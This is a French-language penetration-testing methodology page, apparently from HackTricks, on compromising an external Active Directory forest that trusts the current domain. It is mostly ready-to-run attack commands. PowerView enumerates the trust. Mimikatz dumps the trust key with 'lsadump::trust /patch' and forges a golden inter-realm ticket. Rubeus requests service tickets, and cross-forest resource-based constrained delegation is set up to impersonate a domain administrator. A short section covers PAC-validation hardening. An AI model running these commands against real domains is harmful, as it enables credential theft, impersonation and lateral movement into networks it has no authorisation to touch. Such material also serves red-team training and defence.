# <span class="translation-source-anchor" id="external-forest-domain---oneway-inbound-or-bidirectional"></span>Domaine de forêt externe — unidirectionnel (entrant) ou bidirectionnel

{{#include ../../banners/hacktricks-training.md}}

Dans ce scénario, un domaine externe vous fait confiance (ou vous vous faites mutuellement confiance), ce qui peut vous donner une certaine forme d’accès à ce domaine.

## <span class="translation-source-anchor" id="enumeration"></span>Énumération

Tout d’abord, vous devez **énumérer** la **relation d’approbation** :

```bash
Get-DomainTrust
SourceName      : a.domain.local   --> Current domain
TargetName      : domain.external  --> Destination domain
TrustType       : WINDOWS-ACTIVE_DIRECTORY
TrustAttributes :
TrustDirection  : Inbound          --> Inboud trust
WhenCreated     : 2/19/2021 10:50:56 PM
WhenChanged     : 2/19/2021 10:50:56 PM

# Get name of DC of the other domain
Get-DomainComputer -Domain domain.external -Properties DNSHostName
dnshostname
-----------
dc.domain.external

# Groups that contain users outside of its domain and return its members
Get-DomainForeignGroupMember -Domain domain.external
GroupDomain             : domain.external
GroupName               : Administrators
GroupDistinguishedName  : CN=Administrators,CN=Builtin,DC=domain,DC=external
MemberDomain            : domain.external
MemberName              : S-1-5-21-3263068140-2042698922-2891547269-1133
MemberDistinguishedName : CN=S-1-5-21-3263068140-2042698922-2891547269-1133,CN=ForeignSecurityPrincipals,DC=domain,
                          DC=external

# Get name of the principal in the current domain member of the cross-domain group
ConvertFrom-SID S-1-5-21-3263068140-2042698922-2891547269-1133
DEV\External Admins

# Get members of the cros-domain group
Get-DomainGroupMember -Identity "External Admins" | select MemberName
MemberName
----------
crossuser

# Lets list groups members
## Check how the "External Admins" is part of the Administrators group in that DC
Get-NetLocalGroupMember -ComputerName dc.domain.external
ComputerName : dc.domain.external
GroupName    : Administrators
MemberName   : SUB\External Admins
SID          : S-1-5-21-3263068140-2042698922-2891547269-1133
IsGroup      : True
IsDomain     : True

# You may also enumerate where foreign groups and/or users have been assigned
# local admin access via Restricted Group by enumerating the GPOs in the foreign domain.

# Additional trust hygiene checks (AD RSAT / AD module)
Get-ADTrust -Identity domain.external -Properties SelectiveAuthentication,SIDFilteringQuarantined,SIDFilteringForestAware,TGTDelegation,ForestTransitive
```

> `SelectiveAuthentication`/`SIDFiltering*` vous permettent de déterminer rapidement si les chemins d’abus inter-forêts (RBCD, SIDHistory) sont susceptibles de fonctionner sans prérequis supplémentaires.<sup>[[2]](#references)</sup>

L’énumération précédente a révélé que l’utilisateur **`crossuser`** appartient au groupe **`External Admins`** , qui dispose d’un **accès administrateur** au **contrôleur de domaine du domaine externe**.

## <span class="translation-source-anchor" id="initial-access"></span>Accès initial

Si vous n’avez **pas réussi** à trouver d’accès **particulier** pour votre utilisateur dans l’autre domaine, vous pouvez toujours revenir à la méthodologie Active Directory et tenter une **élévation de privilèges à partir d’un utilisateur non privilégié** (par exemple, avec le kerberoasting) :

Vous pouvez utiliser les **fonctions Powerview** pour **énumérer** **l’autre domaine** à l’aide du paramètre `-Domain`, par exemple :

```bash
Get-DomainUser -SPN -Domain domain_name.local | select SamAccountName
```


{{#ref}}
./
{{#endref}}

## <span class="translation-source-anchor" id="impersonation"></span>Usurpation d’identité

### <span class="translation-source-anchor" id="logging-in"></span>Connexion

En utilisant une méthode classique avec les identifiants de l’utilisateur qui a accès au domaine externe, vous devriez pouvoir y accéder :

```bash
Enter-PSSession -ComputerName dc.external_domain.local -Credential domain\administrator
```

### <span class="translation-source-anchor" id="sid-history-abuse"></span>Abus de l’historique des SID

Vous pouvez également exploiter l’[**historique des SID**](sid-history-injection.md) au travers d’une relation d’approbation entre forêts.

Si un utilisateur est migré **d’une forêt vers une autre** et que le **filtrage des SID n’est pas activé**, il devient possible d’**ajouter un SID provenant de l’autre forêt**, et ce **SID** sera **ajouté** au **jeton de l’utilisateur** lors de l’authentification **au travers de la relation d’approbation**.

> [!WARNING]
> Pour rappel, vous pouvez obtenir la clé de signature avec
>
> ```bash
> Invoke-Mimikatz -Command '"lsadump::trust /patch"' -ComputerName dc.domain.local
> ```

Vous pourriez **signer avec** la clé **de confiance** un **TGT usurpant l’identité** de l’utilisateur du domaine actuel.

```bash
# Get a TGT for the cross-domain privileged user to the other domain
Invoke-Mimikatz -Command '"kerberos::golden /user:<username> /domain:<current domain> /SID:<current domain SID> /rc4:<trusted key> /target:<external.domain> /ticket:C:\path\save\ticket.kirbi"'

# Use this inter-realm TGT to request a TGS in the target domain to access the CIFS service of the DC
## We are asking to access CIFS of the external DC because in the enumeration we show the group was part of the local administrators group
Rubeus.exe asktgs /service:cifs/dc.domain.external /domain:dc.domain.external /dc:dc.domain.external /ticket:C:\path\save\ticket.kirbi /nowrap

# Now you have a TGS to access the CIFS service of the domain controller
```

### <span class="translation-source-anchor" id="full-way-impersonating-the-user"></span>Méthode complète d’usurpation de l’identité de l’utilisateur

```bash
# Get a TGT of the user with cross-domain permissions
Rubeus.exe asktgt /user:crossuser /domain:sub.domain.local /aes256:70a673fa756d60241bd74ca64498701dbb0ef9c5fa3a93fe4918910691647d80 /opsec /nowrap

# Get a TGT from the current domain for the target domain for the user
Rubeus.exe asktgs /service:krbtgt/domain.external /domain:sub.domain.local /dc:dc.sub.domain.local /ticket:doIFdD[...snip...]MuSU8= /nowrap

# Use this inter-realm TGT to request a TGS in the target domain to access the CIFS service of the DC
## We are asking to access CIFS of the external DC because in the enumeration we show the group was part of the local administrators group
Rubeus.exe asktgs /service:cifs/dc.domain.external /domain:dc.domain.external /dc:dc.domain.external /ticket:doIFMT[...snip...]5BTA== /nowrap

# Now you have a TGS to access the CIFS service of the domain controller
```

### <span class="translation-source-anchor" id="cross-forest-rbcd-when-you-control-a-machine-account-in-the-trusting-forest-no-sid-filtering--selective-auth"></span>RBCD inter-forêts lorsque vous contrôlez un compte d’ordinateur dans la forêt qui accorde la confiance (sans filtrage des SID ni authentification sélective)

Si votre principal étranger (FSP) vous permet d’appartenir à un groupe pouvant écrire des objets ordinateur dans la forêt qui accorde la confiance (par ex. `Account Operators`, groupe d’approvisionnement personnalisé), vous pouvez configurer la **délégation contrainte basée sur les ressources** sur un hôte cible de cette forêt et usurper l’identité de n’importe quel utilisateur sur cet hôte :

```bash
# 1) From the trusted domain, create or compromise a machine account (MYLAB$) you control
# 2) In the trusting forest (domain.external), set msDS-AllowedToAct on the target host for that account
Set-ADComputer -Identity victim-host$ -PrincipalsAllowedToDelegateToAccount MYLAB$
# or with PowerView
Set-DomainObject victim-host$ -Set @{'msds-allowedtoactonbehalfofotheridentity'=$sidbytes_of_MYLAB}

# 3) Use the inter-forest TGT to perform S4U to victim-host$ and get a CIFS ticket as DA of the trusting forest
Rubeus.exe s4u /ticket:interrealm_tgt.kirbi /impersonate:EXTERNAL\Administrator /target:victim-host.domain.external /protocol:rpc
```

Cela ne fonctionne que lorsque **SelectiveAuthentication est désactivé** et que le **filtrage des SID** ne supprime pas le SID que vous contrôlez. C’est une méthode rapide de déplacement latéral qui évite la falsification de SIDHistory et qui est souvent négligée lors de l’examen des relations d’approbation.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="pac-validation-hardening"></span>Renforcement de la validation PAC

Les mises à jour de la validation des signatures PAC pour **CVE-2024-26248**/**CVE-2024-29056** imposent la signature des tickets inter-forêts. En **mode de compatibilité**, les chemins PAC/SIDHistory/S4U inter-domaines forgés peuvent encore fonctionner sur les contrôleurs de domaine non corrigés. En **mode d’application**, les données PAC non signées ou falsifiées qui traversent une relation d’approbation de forêt sont rejetées, sauf si vous disposez également de la clé d’approbation de la forêt cible. Les substitutions dans le Registre (`PacSignatureValidationLevel`, `CrossDomainFilteringLevel`) peuvent affaiblir ces protections tant qu’elles restent disponibles.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [Microsoft KB5037754 – Modifications de la validation PAC pour CVE-2024-26248 et CVE-2024-29056](https://support.microsoft.com/en-au/topic/how-to-manage-pac-validation-changes-related-to-cve-2024-26248-and-cve-2024-29056-6e661d4f-799a-4217-b948-be0a1943fef1)
- [2] [Spécification MS-PAC – Détails sur le filtrage SID et la transformation des revendications](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-pac/55fc19f2-55ba-4251-8a6a-103dd7c66280)

{{#include ../../banners/hacktricks-training.md}}
